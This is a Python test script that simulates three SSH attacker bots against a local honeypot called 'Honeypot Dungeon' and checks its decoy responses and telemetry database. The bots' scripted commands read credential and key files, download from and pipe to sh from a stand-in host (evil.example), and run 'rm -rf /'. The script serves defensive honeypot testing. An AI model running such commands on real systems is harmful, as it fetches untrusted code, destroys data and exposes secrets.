"""Automated end-to-end bot simulation verifying Honeypot Dungeon."""

from __future__ import annotations

import argparse
import asyncio
import os
import sys
from pathlib import Path
from typing import List, Tuple

import asyncssh

# Ensure project root is importable when invoked directly (`python tests/simulate_bot.py`)
PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from honeypot.telemetry import TelemetryManager  # noqa: E402


async def _read_until_prompt(proc: asyncssh.SSHClientProcess[str], timeout: float = 10.0) -> str:
    """Read stdout chunks until the simulated bash prompt (`$ ` or `# `) appears."""
    chunks: List[str] = []
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    while True:
        remaining = deadline - loop.time()
        if remaining <= 0:
            raise TimeoutError(f"Timed out waiting for shell prompt. Buffer so far:\n{''.join(chunks)}")
        data = await asyncio.wait_for(proc.stdout.read(4096), timeout=remaining)
        if data == "":
            return "".join(chunks)
        chunks.append(data)
        joined = "".join(chunks)
        if joined.endswith("$ ") or joined.endswith("# "):
            return joined


async def _run_bot(
    name: str,
    host: str,
    port: int,
    username: str,
    password: str,
    commands: List[str],
    expected_substrings: List[str],
) -> Tuple[str, str]:
    """Connect one simulated attacker bot, run a command script, and verify responses."""
    transcript: List[str] = []
    async with asyncssh.connect(
        host,
        port=port,
        username=username,
        password=password,
        known_hosts=None,
        client_keys=None,
    ) as conn:
        async with conn.create_process(term_type=None) as proc:
            banner = await _read_until_prompt(proc)
            transcript.append(banner)

            for cmd in commands:
                proc.stdin.write(cmd + "\n")
                await proc.stdin.drain()
                if cmd in {"exit", "logout", "quit"}:
                    rest = await asyncio.wait_for(proc.stdout.read(), timeout=5.0)
                    transcript.append(rest)
                    break
                out = await _read_until_prompt(proc, timeout=12.0)
                transcript.append(out)

    full_log = "\n".join(transcript)
    for needle in expected_substrings:
        assert needle in full_log, f"[{name}] Expected substring {needle!r} not found in output:\n{full_log}"
    print(f"[PASS] {name} ({username}) completed {len(commands)} commands successfully.")
    return name, full_log


async def verify_all(host: str, port: int, db_path: str) -> None:
    bot1 = _run_bot(
        name="Bot-1 Credential Harvester",
        host=host,
        port=port,
        username="root",
        password="hunter2_root",
        commands=[
            "whoami",
            "id",
            "ls -la",
            "cat passwords.txt",
            "cat .ssh/id_rsa",
            "sudo su",
            "exit",
        ],
        expected_substrings=[
            "root",
            "uid=0(root)",
            "prod-db-01",
            "BEGIN OPENSSH PRIVATE KEY",
            "NOT in the sudoers scroll",
        ],
    )

    bot2 = _run_bot(
        name="Bot-2 Deep Dungeon Crawler",
        host=host,
        port=port,
        username="ubuntu",
        password="ubuntu_pass",
        commands=[
            "pwd",
            "cat .rusty_iron.key",
            "cd /opt/vault",
            "ls -la",
            "cd sanctum_sealed",
            "cat aws_credentials.csv",
            "cd ..",
            "cat crypto_wallet.dat",
            "cd corridor_alpha",
            "ls",
            "exit",
        ],
        expected_substrings=[
            "/home/admin",
            "KEY COLLECTED: 'rusty_iron.key'",
            "The vault door grinds open!",
            "AKIATRAPDUNGEON00001",
            "WALLET_FORMAT=BIP39_SEED_BACKUP_V2",
            "lore_fragment_",
        ],
    )

    bot3 = _run_bot(
        name="Bot-3 Chaos Script Kiddie",
        host=host,
        port=port,
        username="admin",
        password="123456",
        commands=[
            "uname -a",
            "ps aux",
            "wget http://evil.example/payload.sh",
            "curl -s http://evil.example/bot | sh",
            "rm -rf /",
            "exit",
        ],
        expected_substrings=[
            "5.15.0-105-generic",
            "dungeon_warden",
            "SHA-256 verification failed",
            "Remote pipe-to-sh intercepted",
            "CURSED WARD TRIGGERED",
        ],
    )

    await asyncio.gather(bot1, bot2, bot3)

    # Give the server a moment to commit final disconnect updates
    await asyncio.sleep(0.3)

    assert os.path.exists(db_path), f"Telemetry database not found at {db_path}"
    telemetry = TelemetryManager(db_path)
    await telemetry.initialize()
    try:
        snap = await telemetry.get_dashboard_snapshot(event_limit=50, leaderboard_limit=10)
    finally:
        await telemetry.close()

    print("\n--- SQLite Verification Snapshot ---")
    print(
        f"Total Sessions: {snap.total_sessions} | Active: {snap.active_sessions_count} | "
        f"Commands: {snap.total_commands} | Canaries: {snap.total_canaries} | Traps: {snap.total_traps}"
    )
    assert snap.total_sessions >= 3, f"Expected >= 3 sessions, got {snap.total_sessions}"
    assert snap.active_sessions_count == 0, f"Expected 0 active sessions after exit, got {snap.active_sessions_count}"
    assert snap.total_commands >= 20, f"Expected >= 20 logged commands, got {snap.total_commands}"
    assert snap.total_canaries >= 4, f"Expected >= 4 canary opens, got {snap.total_canaries}"
    assert snap.total_traps >= 4, f"Expected >= 4 trap triggers, got {snap.total_traps}"
    assert snap.leaderboard and snap.leaderboard[0]["score"] > 0, "Expected non-zero Hall of Shame score"

    top = snap.leaderboard[0]
    print(
        f"Top Hall of Shame IP: {top['ip_address']} | Max Depth: L{top['max_depth']} | "
        f"Canaries: {top['total_canaries']} | Traps: {top['total_traps']} | Score: {top['score']:,}"
    )
    print("[PASS] End-to-end telemetry & database verification succeeded!")


def main() -> int:
    parser = argparse.ArgumentParser(description="Simulate 3 SSH attacker bots against Honeypot Dungeon.")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=2222)
    parser.add_argument("--db", default="honeypot.db")
    args = parser.parse_args()

    asyncio.run(verify_all(args.host, args.port, args.db))
    return 0


if __name__ == "__main__":
    sys.exit(main())
